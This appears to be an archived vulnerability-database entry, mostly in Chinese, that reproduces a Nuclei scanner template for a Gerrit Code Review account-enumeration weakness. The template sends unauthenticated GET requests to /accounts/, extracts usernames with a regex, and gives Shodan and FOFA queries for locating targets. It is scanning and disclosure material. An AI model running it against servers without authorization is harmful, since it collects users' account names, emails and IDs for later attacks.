---
title: 'gerrit-account-enum: Gerrit Code Review - Account Enumeration'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Gerrit Code Review
published: '2026-01-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/gerrit-account-enum.yaml
biupoc_url: https://poc.biu.life/ti/R_PT8VCa2_uaWQZ6slk2_4s_NGmfDzr2GTTA40PFi-axmSKIHbbIjiPXWYee-OfjcRDclhRECOZlprzu28kC9_1ELhiHP0JQxoBrm7w
references:
- https://pentest-tools.com/vulnerabilities-exploits/gerrit-code-review-account-enumeration_28696
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/gerrit-account-enum.yaml
- https://gerrit-review.googlesource.com/Documentation/config-accounts.html
- https://review.opendev.org/Documentation/rest-api-accounts.html
- https://github.com/projectdiscovery/nuclei-templates
- https://cve.imfht.com/poc_detail/63aafa22acf01f451f4786cb0d0bf72ba171deec
---

# gerrit-account-enum: Gerrit Code Review - Account Enumeration

> 数据来源：[BiuPoC](https://poc.biu.life/ti/R_PT8VCa2_uaWQZ6slk2_4s_NGmfDzr2GTTA40PFi-axmSKIHbbIjiPXWYee-OfjcRDclhRECOZlprzu28kC9_1ELhiHP0JQxoBrm7w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Gerrit Code Review
- **收录日期**：2026-01-24
- **PoC 状态**：Public

## 描述

Gerrit Code Review exposes the /accounts/ REST API endpoint which can be used to enumerate user accounts.The endpoint allows querying for accounts by username, email, or name, potentially revealing sensitive user information including account IDs, names, emails, and usernames without authentication.

## PoC

```yaml
id: gerrit-account-enum

info:
  name: Gerrit Code Review - Account Enumeration
  author: DhiyaneshDk
  severity: medium
  description: |
    Gerrit Code Review exposes the /accounts/ REST API endpoint which can be used to enumerate user accounts.The endpoint allows querying for accounts by username, email, or name, potentially revealing sensitive user information including account IDs, names, emails, and usernames without authentication.
  reference:
    - https://gerrit-review.googlesource.com/Documentation/rest-api-accounts.html
    - https://gerrit-documentation.storage.googleapis.com/Documentation/2.11/rest-api-accounts.html
  metadata:
    max-request: 2
    verified: true
    shodan-query: title:"Gerrit Code Review"
    fofa-query: title="Gerrit Code Review"
  tags: gerrit,enum,exposure,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/accounts/?q=a&n=10"
      - "{{BaseURL}}/accounts/?suggest&q=a&n=10"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "_account_id"
          - "username"
        condition: and

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        name: usernames
        part: body
        group: 1
        regex:
          - '"username":\s*"([^"]+)"'
# digest: 490a0046304402202ba16fa839aa2ec23cc8b78871f88b7c1669434aa25ac28861fd6c64dbc2aea9022077e6ee34e4d5dbbb43531af4d2727073ce83dbabd97183e4f97f9d9f31caa225:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_gerrit-account-enum-gerrit-code-review-account-enumeration.yaml`](../../pocs/2026/2026_gerrit-account-enum-gerrit-code-review-account-enumeration.yaml)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/gerrit-code-review-account-enumeration_28696
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/gerrit-account-enum.yaml
- https://gerrit-review.googlesource.com/Documentation/config-accounts.html
- https://review.opendev.org/Documentation/rest-api-accounts.html
- https://github.com/projectdiscovery/nuclei-templates
- https://cve.imfht.com/poc_detail/63aafa22acf01f451f4786cb0d0bf72ba171deec
